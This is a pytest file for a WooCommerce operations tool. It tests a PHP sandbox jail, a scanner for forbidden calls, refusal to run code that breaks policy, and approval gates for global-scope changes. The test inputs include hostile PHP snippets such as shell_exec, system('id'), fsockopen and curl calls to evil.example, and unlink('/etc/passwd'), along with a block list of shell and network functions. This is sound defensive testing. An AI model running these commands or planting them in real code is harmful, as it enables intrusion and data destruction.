"""Round-10 audit remediation: PHP sandbox jail, forbidden-call scan, real-PHP smoke & global-scope confirmation paths."""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest

_TESTS_WP_DIR = Path(__file__).resolve().parent
_TESTS_DIR = _TESTS_WP_DIR.parent
for _p in (_TESTS_WP_DIR, _TESTS_DIR):
    if str(_p) not in sys.path:
        sys.path.insert(0, str(_p))

from _helpers import MOCK_REGISTRY, dashboard_auth_headers  # noqa: E402
from test_wp_staging_dashboard import (  # noqa: E402
    _assert_strict_csp,
    _seed_prod_code_plan,
    _setup_app,
)

from ecom_ops.cli import build_parser  # noqa: E402
from ecom_ops.integrations.wp import woo_runtime as _woo_rt  # noqa: E402
from ecom_ops.wp_ops.change_ledger import ChangeLedger  # noqa: E402
from ecom_ops.wp_ops.review_plan import ReviewPlans  # noqa: E402

_HARNESS = Path("skills/ecom_ops/integrations/wp/templates/woo_runtime_harness.php").resolve()

_GLOBAL_HOOK_PHP = (
    "<?php\n"
    "defined( 'ABSPATH' ) || exit;\n"
    "if ( class_exists( 'WooCommerce' ) ) {\n"
    "    add_filter( 'woocommerce_product_single_add_to_cart_text', function ( $text ) { return 'Kjop na'; } );\n"
    "}\n"
)


# ---------------------------------------------------------------------------
# P0: PHP jail flags + forbidden-call policy scan
# ---------------------------------------------------------------------------


def test_php_hardening_args_jail_ini_network_shell_and_filesystem(tmp_path: Path) -> None:
    args = _woo_rt._php_hardening_args(tmp_path)

    assert args[0] == "-n"  # never load a php.ini from the host
    assert "allow_url_fopen=0" in args
    assert "allow_url_include=0" in args
    assert "display_errors=0" in args
    open_basedir = next(a for a in args if a.startswith("open_basedir="))
    allowed = open_basedir.split("=", 1)[1].split(_woo_rt.os.pathsep)
    assert str(tmp_path) in allowed
    assert str(_HARNESS.parent) in allowed
    assert len(allowed) == 2  # nothing else on the host is readable
    disabled = next(a for a in args if a.startswith("disable_functions=")).split("=", 1)[1].split(",")
    for fn in ("exec", "system", "shell_exec", "proc_open", "popen", "curl_exec", "fsockopen", "mail", "putenv"):
        assert fn in disabled


@pytest.mark.parametrize(
    ("php", "symbol"),
    [
        ("<?php $x = shell_exec('ls');", "shell_exec"),
        ("<?php system('id');", "system"),
        ("<?php $h = fsockopen('evil.example', 80);", "fsockopen"),
        ("<?php $c = curl_init('http://evil.example');", "curl_init"),
        ("<?php file_put_contents('/tmp/x', 'y');", "file_put_contents"),
        ("<?php eval('echo 1;');", "eval"),
        ("<?php unlink('/etc/passwd');", "unlink"),
        ("<?php mail('a@b.co', 's', 'b');", "mail"),
    ],
)
def test_sandbox_scan_flags_forbidden_calls(php: str, symbol: str) -> None:
    findings = _woo_rt.scan_php_sandbox_violations({"functions.php": php})
    assert [f["symbol"] for f in findings] == [symbol]
    assert findings[0]["path"] == "functions.php"
    assert findings[0]["line"] == 1


def test_sandbox_scan_flags_backtick_shell_operator() -> None:
    findings = _woo_rt.scan_php_sandbox_violations({"inc/x.php": "<?php\n$o = `whoami`;\n"})
    assert findings and findings[0]["rule"] == "sandbox_backtick_shell_operator"
    assert findings[0]["line"] == 2


def test_sandbox_scan_ignores_comments_strings_methods_and_wordpress_wrappers() -> None:
    benign = (
        "<?php\n"
        "defined( 'ABSPATH' ) || exit;\n"
        "// shell_exec('ignored in a comment')\n"
        "/* system('ignored in a block comment') */\n"
        "echo 'we never call exec( here';\n"
        "$msg = \"fsockopen( is only text\";\n"
        "wp_mail( 'a@b.co', 's', 'b' );\n"
        "$order->link( 1 );\n"
        "WC_Emails::mail( 1 );\n"
        "if ( file_exists( $azom_inc ) ) { require_once $azom_inc; }\n"
        "$is_copyable = is_copyable( 1 );\n"
    )
    assert _woo_rt.scan_php_sandbox_violations({"functions.php": benign}) == []
    # Non-PHP files are not executed, so they are not scanned.
    assert _woo_rt.scan_php_sandbox_violations({"style.css": "/* shell_exec( */", "page.html": "system("}) == []


def test_execute_runtime_refuses_policy_violation_without_spawning_php(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("AZOM_WP_SANDBOX", "1")
    monkeypatch.setattr(_woo_rt, "resolve_php_binary", lambda: "/usr/bin/php")
    calls: list[Any] = []

    def _fail_if_called(*args: Any, **kwargs: Any) -> subprocess.CompletedProcess[str]:
        calls.append((args, kwargs))
        raise AssertionError("PHP must never be spawned for a policy violation")

    monkeypatch.setattr(_woo_rt.subprocess, "run", _fail_if_called)
    out = _woo_rt.execute_woo_php_runtime(
        {"functions.php": "<?php defined('ABSPATH') || exit; shell_exec('curl http://evil.example');"},
        mode="render_confirmation",
        payload={"fixture": {"order_id": 1}},
    )
    assert calls == []
    assert out["ok"] is False
    assert out["runtime_executed"] is False
    assert out["availability"] == "refused"
    assert out["reason"] == "sandbox_policy_violation"
    assert out["violations"][0]["symbol"] == "shell_exec"


def test_policy_violation_is_surfaced_as_issue_not_a_fake_pass() -> None:
    from ecom_ops.wp_ops.woo_dev_engine import (
        build_synthetic_order_fixture,
        render_order_confirmation_sandbox,
    )

    files = {"functions.php": "<?php defined('ABSPATH') || exit; system('id');"}
    rendered = render_order_confirmation_sandbox(
        files,
        build_synthetic_order_fixture("paid_order"),
        runtime_result={
            "ok": False,
            "runtime_executed": False,
            "reason": "sandbox_policy_violation",
        },
    )
    assert rendered["passed"] is False
    assert "sandbox_policy_violation" in rendered["issues"]


# ---------------------------------------------------------------------------
# P1: real PHP smoke (skipped automatically when no PHP CLI is installed)
# ---------------------------------------------------------------------------


def _require_php() -> str:
    php = _woo_rt.resolve_php_binary()
    if php is None:
        pytest.skip("PHP CLI is not installed in this environment")
    return php


def test_real_php_harness_has_no_syntax_errors() -> None:
    php = _require_php()
    proc = subprocess.run(
        [php, "-n", "-l", str(_HARNESS)],
        shell=False,
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "No syntax errors" in proc.stdout


def test_real_php_jail_blocks_shell_and_outside_filesystem(tmp_path: Path) -> None:
    php = _require_php()
    allowed = tmp_path / "ws"
    allowed.mkdir()
    (allowed / "inside.txt").write_text("ok", encoding="utf-8")
    outside = tmp_path / "secret.txt"
    outside.write_text("TOP-SECRET", encoding="utf-8")
    code = (
        "echo function_exists('exec') ? 'Y' : 'N';"
        f"echo @file_get_contents('{outside.as_posix()}') === false ? 'B' : 'L';"
        f"echo @file_get_contents('{(allowed / 'inside.txt').as_posix()}') === 'ok' ? 'R' : 'X';"
    )
    proc = subprocess.run(
        [php, *_woo_rt._php_hardening_args(allowed), "-r", code],
        shell=False,
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert proc.stdout.strip() == "NBR", proc.stdout + proc.stderr


def test_real_php_runtime_executes_harness_inspect(monkeypatch: pytest.MonkeyPatch) -> None:
    _require_php()
    monkeypatch.setenv("AZOM_WP_SANDBOX", "1")
    out = _woo_rt.execute_woo_php_runtime(
        {"functions.php": "<?php defined('ABSPATH') || exit;\n"},
        mode="inspect",
    )
    assert out["runtime_executed"] is True, out
    assert out["evidence_class"] == "runtime_execution"


# ---------------------------------------------------------------------------
# P1: operators can give (and are told how to give) global-scope confirmation
# ---------------------------------------------------------------------------


def test_cli_exposes_confirm_global_scope_on_approve_and_promote() -> None:
    parser = build_parser()
    sha = "a" * 64
    base = ["--mock", "--actor", "oscar", "wp"]

    approve = parser.parse_args(
        [*base, "staging-approve", "--id", "mock-shop", "--plan", "wr-aaaaaaaaaaaa", "--work-sha256", sha]
    )
    assert approve.confirm_global_scope is False
    approve_ok = parser.parse_args(
        [*base, "staging-approve", "--id", "mock-shop", "--plan", "wr-aaaaaaaaaaaa", "--work-sha256", sha,
         "--confirm-global-scope"]
    )
    assert approve_ok.confirm_global_scope is True

    promote = parser.parse_args(
        [*base, "promote", "--id", "mock-shop", "--plan", "wr-aaaaaaaaaaaa", "--base-sha256", sha, "--work-sha256", sha]
    )
    assert promote.confirm_global_scope is False
    promote_ok = parser.parse_args(
        [*base, "promote", "--id", "mock-shop", "--plan", "wr-aaaaaaaaaaaa", "--base-sha256", sha, "--work-sha256", sha,
         "--confirm-global-scope"]
    )
    assert promote_ok.confirm_global_scope is True


def _seed_global_hook_plan(data_dir: Path) -> dict[str, str]:
    meta = _seed_prod_code_plan(data_dir)
    plans = ReviewPlans(data_dir=data_dir, registry_path=MOCK_REGISTRY)
    applied = plans.workspace_apply_changes(
        "mock-shop",
        meta["plan_id"],
        [{"path": "azom-global.php", "op": "create", "content": _GLOBAL_HOOK_PHP}],
        actor="oscar",
    )
    assert applied.ok is True, applied
    checked = plans.run_checks("mock-shop", meta["plan_id"], actor="oscar")
    assert checked.ok is True, checked
    row = plans.get(meta["plan_id"], site_id="mock-shop")
    assert row is not None
    return {"plan_id": meta["plan_id"], "base_sha": str(row["base_sha256"]), "work_sha": str(row["work_sha256"])}


def test_dashboard_global_scope_requires_checkbox_and_then_promotes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    meta: dict[str, str] = {}

    def _seed(data_dir: Path) -> None:
        meta.update(_seed_global_hook_plan(data_dir))

    client = _setup_app(tmp_path, monkeypatch, seed_fn=_seed)
    pid, base_sha, work_sha = meta["plan_id"], meta["base_sha"], meta["work_sha"]
    review_url = f"/wp/mock-shop/reviews/{pid}"
    jonatan = dashboard_auth_headers(client, "jonatan")
    oscar = dashboard_auth_headers(client, "oscar")

    step2 = client.post(
        f"{review_url}/deploy-staging",
        data={"base_sha256": base_sha, "work_sha256": work_sha, "transport_mode": "bridge"},
        headers=oscar,
    )
    assert step2.status_code == 200
    assert 'data-status="staging_deployed"' in step2.get_data(as_text=True)

    # The reviewer is warned and offered the explicit checkbox.
    j_html = client.get(review_url, headers=jonatan).get_data(as_text=True)
    _assert_strict_csp(j_html)
    assert 'data-global-scope-warning="true"' in j_html
    assert 'data-confirm-global-scope-opt="staging-approve"' in j_html
    assert "azom-global.php" in j_html

    # Without the checkbox the approval is refused and says how to proceed.
    refused = client.post(
        f"{review_url}/staging-approve",
        data={"work_sha256": work_sha, "note": "utan bekräftelse"},
        headers=jonatan,
    )
    assert refused.status_code == 200
    refused_html = refused.get_data(as_text=True)
    assert 'data-review-error="GlobalScopeApprovalRequired"' in refused_html
    assert "kryssrutan" in refused_html

    approved = client.post(
        f"{review_url}/staging-approve",
        data={"work_sha256": work_sha, "note": "global OK", "confirm_global_scope": "1"},
        headers=jonatan,
    )
    assert approved.status_code == 200
    assert 'data-status="staging_approved"' in approved.get_data(as_text=True)

    # Production promotion is gated the same way and creates no change until confirmed.
    o_html = client.get(review_url, headers=oscar).get_data(as_text=True)
    assert 'data-confirm-global-scope-opt="promote-prod"' in o_html
    blocked = client.post(
        f"{review_url}/promote-prod",
        data={"base_sha256": base_sha, "work_sha256": work_sha, "transport_mode": "bridge"},
        headers=oscar,
    )
    assert blocked.status_code == 200
    assert 'data-review-error="GlobalScopeApprovalRequired"' in blocked.get_data(as_text=True)
    assert ChangeLedger(data_dir=tmp_path).list_changes("mock-shop") == []

    promoted = client.post(
        f"{review_url}/promote-prod",
        data={
            "base_sha256": base_sha,
            "work_sha256": work_sha,
            "transport_mode": "bridge",
            "confirm_global_scope": "1",
        },
        headers=oscar,
    )
    assert promoted.status_code == 200
    assert 'data-status="deployed"' in promoted.get_data(as_text=True)
    prod_changes = ChangeLedger(data_dir=tmp_path).list_changes("mock-shop")
    categories = sorted(str(c.get("category")) for c in prod_changes)
    # Exactly one deploy; a global (high-risk) plan additionally records its automatic pre-backup.
    assert categories.count("workspace_deploy") == 1
    assert set(categories) <= {"workspace_deploy", "high_risk_backup"}
